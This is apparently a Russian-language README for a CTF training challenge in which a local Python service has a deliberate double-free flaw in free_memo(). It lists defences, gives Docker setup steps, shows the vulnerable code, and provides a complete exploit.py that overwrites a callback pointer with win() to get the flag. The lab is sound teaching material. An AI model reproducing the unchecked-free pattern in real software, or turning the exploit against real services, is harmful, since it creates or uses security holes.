# 🚀 CTF Challenge: Double Free in Python

## 📌 Описание уязвимости

Данный сервис содержит уязвимость **Double Free**, позволяющую злоумышленнику перезаписать указатель на callback функцию и выполнить произвольный код. Уязвимость возникает из-за отсутствия проверки повторного освобождения памяти в функции `free_memo()`.

## 🛡️ Способы защиты

Чтобы защититься от Double Free атак, необходимо использовать следующие механизмы:

- **Проверка флага freed** — перед освобождением памяти проверять, не была ли она уже освобождена.
- **Обнуление указателей** — после освобождения устанавливать указатели в NULL.
- **Sanitizers** — использовать AddressSanitizer для обнаружения уязвимостей.
- **Безопасные обертки** — использовать обертки над функциями управления памятью.

## 🛠 Инструкция по запуску

### 📌 Требования

- **Docker**
- **Docker Compose**

### 🚀 Развертывание в Docker

1. Перейдите в директорию проекта:
    
    ```sh
    cd Double_Free
    ```
    
2. Запустите контейнер:
    
    ```sh
    docker-compose up --build -d
    ```
    
3. Подключитесь к сервису через `nc` (в новом терминале):
    
    ```sh
    nc localhost 9999
    ```
    

## 🔍 Описание уязвимости в данном приложении

### 📌 Как работает эксплойт

1. В коде программы присутствует функция `free_memo()`, которая не проверяет, была ли память уже освобождена.
    
2. Это позволяет освободить один и тот же chunk дважды (Double Free).
    
3. После Double Free можно перезаписать данные в структуре `MemoChunk`, включая указатель `callback`.
    
4. Если злоумышленник подставит в `callback` адрес функции `win()`, программа выдаст флаг.
    

**Критический участок кода:**

```python
def free_memo(index):
    """Освобождает 'память' по индексу. (УЯЗВИМАЯ ВЕРСИЯ)"""
    if index in heap:  # ⚠️ Уязвимость: нет проверки heap[index]['freed']
        heap[index]['freed'] = True
        print(f"Chunk {index} freed.")
    else:
        print("Invalid index.")
```

### 📌 Структура MemoChunk

```python
class MemoChunk(ctypes.Structure):
    _fields_ = [
        ('data', ctypes.c_char * 32),   # 32 байта данных
        ('callback', ctypes.c_void_p)   # 8 байт - указатель на функцию
    ]
```

## 🎯 POC-эксплоит

Создайте файл `exploit.py` и вставьте в него следующий код:

```python
#!/usr/bin/env python3
import socket
import struct
import re

HOST = "localhost"
PORT = 9999

def exploit():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    
    # Получаем адрес win
    data = s.recv(4096).decode()
    print(data)
    
    match = re.search(r'win function is at: (0x[0-9a-fA-F]+)', data)
    if not match:
        print("Не удалось найти адрес win!")
        return
    
    win_addr = int(match.group(1), 16)
    print(f"[+] Найден адрес win: {hex(win_addr)}")
    
    # Шаг 1: Создать memo
    s.recv(1024)
    s.send(b'1\n')
    s.recv(1024)
    s.send(b'TestData\n')
    data = s.recv(1024).decode()
    print(data)
    
    # Шаг 2: Освободить memo
    s.send(b'2\n')
    s.recv(1024)
    s.send(b'0\n')
    data = s.recv(1024).decode()
    print(data)
    
    # Шаг 3: Double Free!
    s.send(b'2\n')
    s.recv(1024)
    s.send(b'0\n')
    data = s.recv(1024).decode()
    print(data)
    print("[+] Double Free выполнен!")
    
    # Шаг 4: Перезаписать chunk
    payload_data = b'A' * 32
    payload_callback = struct.pack('<Q', win_addr)
    payload = payload_data + payload_callback
    payload_hex = payload.hex()
    
    s.send(b'4\n')
    s.recv(1024)
    s.send(b'0\n')
    s.recv(1024)
    s.send(payload_hex.encode() + b'\n')
    data = s.recv(1024).decode()
    print(data)
    print("[+] Callback перезаписан!")
    
    # Шаг 5: Вызвать callback
    s.send(b'5\n')
    s.recv(1024)
    s.send(b'0\n')
    
    # Получаем флаг
    flag = s.recv(4096).decode()
    print("\n" + "="*50)
    print(flag)
    print("="*50)
    
    s.close()

if __name__ == "__main__":
    exploit()
```

### 💡 Запуск эксплойта

После запуска контейнера просто выполните:

```sh
python3 exploit.py
```

## 🎯 Итог

Вы успешно получили флаг! 🎉  

**Формат флага:**

```
practice{...}
```
